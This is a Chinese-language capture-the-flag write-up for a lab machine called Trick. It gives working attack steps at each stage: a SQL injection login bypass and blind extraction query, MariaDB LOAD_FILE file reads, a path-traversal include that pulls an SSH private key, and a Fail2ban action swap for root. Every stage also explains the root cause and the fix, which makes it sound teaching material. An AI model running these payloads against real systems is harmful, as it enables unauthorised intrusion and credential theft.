# Trick — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与复现范围

Trick 将四个连续的业务与主机权限阶段放在同一台靶机中：公开企业门户、Payroll 管理系统、Marketing 网站，以及一台 Linux 主机。玩家从 DNS 和 HTTP 资产枚举开始，逐步进入 Payroll、读取服务端文件、通过 Marketing 网站取得 SSH 会话，最后检查本地服务维护权限。

公开入口为 `http://trick.test/`，SSH 服务使用 TCP 22。将平台分配的目标 IP 替换下面的占位符：

```sh
echo '<TARGET_IP> trick.test' | sudo tee -a /etc/hosts
```

其他虚拟主机名应在枚举过程中发现后再添加，不要预先写入 hosts。

Payroll 应用使用公开的 SourceCodester Employee's Payroll Management System 源码与原始 MariaDB schema；TryToPwn 固定上游提交并保留来源记录。运行时只覆盖数据库连接配置、HTB 管理员记录和 Challenge Flag。对上游正常业务缺陷的修复不改变登录查询中的 SQL 拼接行为。

本 Lab 的四个 Flag 分别位于 MariaDB Challenge 记录、MariaDB 进程可读取的审计文件、Marketing 主机用户目录，以及系统 Root 目录。下文只说明如何在玩家侧取得它们，不包含发布清单中的实际 Flag 值。

## 资料来源

- [HTB Trick](https://www.hackthebox.com/machines/trick)
- [SourceCodester — Employee's Payroll Management System](https://www.sourcecodester.com/php/14475/payroll-management-system-using-phpmysql-source-code.html)
- [Pinned public source mirror](https://github.com/freesourcecode/Payroll-Management-System-Project-in-PHP-with-Source-Code/tree/94f5bc4195b2de2301572f093159a568d016cf97)
- [MariaDB LOAD_FILE()](https://mariadb.com/kb/en/load_file/)
- [PHP include](https://www.php.net/manual/en/function.include.php)
- [Fail2ban documentation](https://fail2ban.readthedocs.io/)

<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN payroll-flag -->
## 第一阶段：Payroll 登录与数据库记录

### 从 DNS 发现业务入口

公开站点只展示企业门户的简短介绍。先确认目标的 PTR 记录，再检查权威 DNS 是否允许区域传送：

```sh
dig -x <TARGET_IP> @<TARGET_IP> +short
dig axfr trick.test @<TARGET_IP>
```

区域传送响应中可以看到 Payroll 虚拟主机记录。将实际发现的名称加入 hosts，然后访问其登录页面。不要因为当前重建使用某个固定名称，就跳过对 DNS 响应的检查。

### 确认登录请求的处理方式

Payroll 使用 SourceCodester 应用的登录表单。表单将 `username` 和 `password` 发送到：

```text
POST /ajax.php?action=login
```

应用的 `admin_class.php` 在 `login()` 中把这两个字段直接拼接到查询：

```php
$qry = $this->db->query(
    "SELECT * FROM users where username = '".$username."' and password = '".$password."' "
);
```

因此，用户名输入不再只是待比较的字符串，也可以改变 SQL 语句结构。使用一个不存在的普通用户名作为基线，观察登录失败响应；再提交一个能使 WHERE 条件成立的输入，确认响应由失败状态变为成功状态：

```sh
curl -sS -X POST 'http://preprod-payroll.trick.test/ajax.php?action=login' \
  --data-urlencode "username=' OR 1=1 -- -" \
  --data-urlencode "password=not-the-password"
```

成功响应代表查询返回了至少一条用户记录，应用据此建立管理员会话。这里不需要知道真实密码。

### 使用布尔响应提取数据库 Flag

登录接口会将查询结果映射为不同响应：查询命中返回 `1`，未命中返回 `3`。这构成了一个布尔判断通道。

MariaDB 的 `IF(condition, 1, 0)` 可以把字符比较结果转换成查询是否命中的条件；`SUBSTRING` 选取目标字符串的一个字符，`ASCII` 将字符转换为整数。将它们组合起来，就可以逐位判断数据库字段内容：

```sql
' OR IF(
  ASCII(SUBSTRING(
    (SELECT flag_value FROM challenge_flags WHERE flag_name='payroll'),
    1,
    1
  )) = 84,
  1,
  0
) = 1 -- -
```

上例只验证第一个字符是否为 ASCII 84。将位置和比较值逐步变化，即可恢复完整的数据库 Flag。实际自动化验收使用二分查找减少每个字符所需的请求数，并将恢复结果与独立发布的答案进行比较。

### 根因与修复

根因是登录查询把用户输入直接拼接到 SQL 文本。SQL 注释符终止了原本的密码比较部分，逻辑运算符又改变了 WHERE 条件的含义。应用只根据查询是否返回记录判断认证结果，因此攻击者可以在不知道密码的情况下建立会话，并进一步把同一个响应差异用作盲注 oracle。

应使用参数化查询，将用户名和密码作为绑定参数传递；密码应使用专用密码哈希函数验证，而不是明文比较。认证失败时应返回一致的外部响应，避免泄露用户是否存在或数据库判断结果。
<!-- TTP-WRITEUP:STAGE:END payroll-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN file-flag -->
## 第二阶段：通过 MariaDB 读取服务端审计文件

### 从配置与文件权限确认边界

完成 Payroll 登录流程后，继续检查数据库账户的权限，以及 MariaDB 进程实际能够读取哪些文件。Payroll 的数据库账户拥有 MariaDB 全局 `FILE` 权限；数据库服务进程以 `mysql` 系统用户运行。

Nginx 虚拟主机配置位于 `/etc/nginx/http.d/trick.conf`。通过前一阶段的 SQL 注入读取该配置，可以确认 Marketing 虚拟主机名称，并看到审计文件所在目录的线索。

### 验证 LOAD_FILE() 的读取能力

MariaDB 的 `LOAD_FILE()` 会尝试以数据库服务器进程的操作系统身份读取指定路径。除了 SQL 账户需要 FILE 权限，文件还必须满足 MariaDB 对路径、权限和大小的要求。

审计文件路径为：

```text
/etc/nginx/audit/payroll-audit.txt
```

为了避免路径字符串中的引号影响注入语句，可以把路径编码为十六进制：

```sql
LOAD_FILE(0x2f6574632f6e67696e782f61756469742f706179726f6c6c2d61756469742e747874)
```

先使用 `LENGTH(LOAD_FILE(...)) > 0` 判断文件是否可读，再将 `TRIM(LOAD_FILE(...))` 作为布尔盲注表达式的目标字符串，逐字符恢复文件内容。读取结果就是本阶段需要提交的审计 Flag。

### 为什么数据库可以读，而 SSH 用户不能

审计目录的所有者为 root，所属组为 mysql，目录权限允许 mysql 组成员遍历；文件本身为 root 所有且可读。MariaDB 进程因此能够进入目录并读取文件。普通 SSH 用户 Michael 不属于该目录的授权组，无法通过普通 shell 直接读取同一文件。

这说明文件访问判断必须同时考虑数据库权限与操作系统权限。SQL 用户获得 FILE 权限后，真正执行文件读取的是 MariaDB 服务进程，而不是发起 HTTP 请求的 PHP 用户。

### 根因与修复

应用数据库账户拥有不必要的全局 FILE 权限，数据库服务账户又能读取敏感审计目录。应移除应用账户的 FILE 权限；如果业务确实需要导入导出文件，应通过 `secure_file_priv` 将文件操作限制到专用目录，并确保该目录不包含配置、密钥或 Flag 等敏感内容。审计文件应放在数据库服务账户无法遍历的目录中。
<!-- TTP-WRITEUP:STAGE:END file-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN marketing-flag -->
## 第三阶段：Marketing 页面包含与 SSH 立足点

### 定位第二个 Web 站点

第二阶段读取的 Nginx 配置揭示了一个独立的 Marketing 虚拟主机。将枚举得到的主机名映射到靶机 IP 后访问该站点。

Marketing 首页通过 `index.php` 的 `page` 参数选择要加载的内容。正常请求会加载站点目录中的页面；继续检查参数处理过程，发现应用先使用一次字符串替换清理路径，再把处理后的值交给 PHP `include`。

### 验证嵌套路径处理

应用使用的过滤逻辑只针对输入中匹配到的 `../` 子串进行替换。输入中重叠的点和斜杠序列在一次替换后仍可能重新组成父目录引用。

例如，对以下参数进行 URL 编码后访问：

```text
page=....//....//....//etc/passwd
```

响应中可以观察到真实的 `/etc/passwd` 内容。再读取 `/proc/self/status`，确认该 PHP-FPM 进程以 Michael 的 UID 运行。这一步很重要：文件读取结果取决于实际执行 PHP 的操作系统身份。

### 读取 SSH 私钥并验证会话

沿用相同的页面包含行为读取：

```text
/home/michael/.ssh/id_rsa
```

将响应中的 OpenSSH 私钥保存到本地文件，并限制文件权限：

```sh
chmod 600 michael_id_rsa
ssh -i michael_id_rsa michael@<TARGET_IP>
```

成功登录后，使用 `id` 确认当前身份和所属组，再读取用户目录中的 User Flag。不要把读取私钥本身当作取得 SSH 权限的证据；必须通过真实 SSH 握手和会话验证。

### 根因与修复

应用将用户可控的页面路径传给 PHP `include`，但仅依赖一次字符串替换来过滤路径。字符串替换不是路径安全边界，重叠编码和不同规范化形式都可能绕过简单过滤。

页面选择应使用服务端固定的路由映射，而不是把请求参数拼接为文件路径。若确实需要从目录加载模板，应先规范化路径，再验证解析后的真实路径始终位于允许的模板目录内；更稳妥的方式是完全避免将用户输入交给 `include`。
<!-- TTP-WRITEUP:STAGE:END marketing-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 第四阶段：利用 Fail2ban 服务维护权限取得 Root

### 检查本地身份与服务管理授权

通过 Marketing 页面取得 SSH 会话后，先确认当前用户身份和所属组：

```sh
id
sudo -n -l
```

Michael 属于 `security` 组，并被允许重启 Fail2ban 服务。继续检查 Fail2ban action 目录和实际 action 文件：

```sh
ls -ld /etc/fail2ban/action.d
ls -l /etc/fail2ban/action.d/iptables-multiport.conf
test -w /etc/fail2ban/action.d && echo DIR_WRITABLE
test -w /etc/fail2ban/action.d/iptables-multiport.conf && echo FILE_WRITABLE
```

目录对 Michael 所属组可写，但现有 action 文件仍由 root 所有且不可直接修改。目录写权限允许删除或替换其中的目录项，因此“文件不可写”并不代表文件内容无法被替换。

### 替换 action 并让 Root 服务执行

Fail2ban 在处理封禁事件时会执行 action 配置中的命令。该服务以 root 身份运行，所以被加载的 action 命令也在 root 权限上下文中执行。

先准备一个保留原有 include 和 action 类型的配置，只改变封禁时执行的命令：

```ini
[INCLUDES]
before = iptables.conf

[Definition]
type = multiport
actionban = cp /root/root.txt /tmp/root.txt; chmod 0644 /tmp/root.txt
```

将文件写入临时目录，再替换原 action 文件并通过允许的 sudo 命令重启服务：

```sh
cat > /tmp/iptables-multiport.conf <<'EOF'
[INCLUDES]
before = iptables.conf

[Definition]
type = multiport
actionban = cp /root/root.txt /tmp/root.txt; chmod 0644 /tmp/root.txt
EOF

rm /etc/fail2ban/action.d/iptables-multiport.conf
cp /tmp/iptables-multiport.conf /etc/fail2ban/action.d/iptables-multiport.conf
sudo /etc/init.d/fail2ban restart
```

重启服务只会加载新配置，并不保证 action 已经执行。还需要触发 sshd jail：从同一来源地址连续提交错误的 SSH 密码，使 Fail2ban 对来源地址执行封禁。封禁发生时，新的 `actionban` 以 root 身份运行，将 Root Flag 复制到临时文件。

等待 jail 的封禁时间结束后重新连接，读取：

```sh
cat /tmp/root.txt
```

该文件内容即为本阶段的 Root Flag。

### 根因与修复

问题来自两个权限边界的组合：普通用户可以修改 root 服务读取的 action 目录项，同时又被允许重启该服务。虽然原 action 文件本身不可写，但目录写权限允许替换它；服务重启后，Fail2ban 以 root 权限加载并执行攻击者控制的配置。

应将 action 目录和其中的文件保持为 root 所有且不可由普通用户组写入；不要授予普通用户重启会执行可变配置的 root 服务的权限。若必须委派服务管理，应通过受限的、不可修改的管理脚本完成，并确保服务加载的所有配置与依赖文件均由可信管理员控制。
<!-- TTP-WRITEUP:STAGE:END root-flag -->
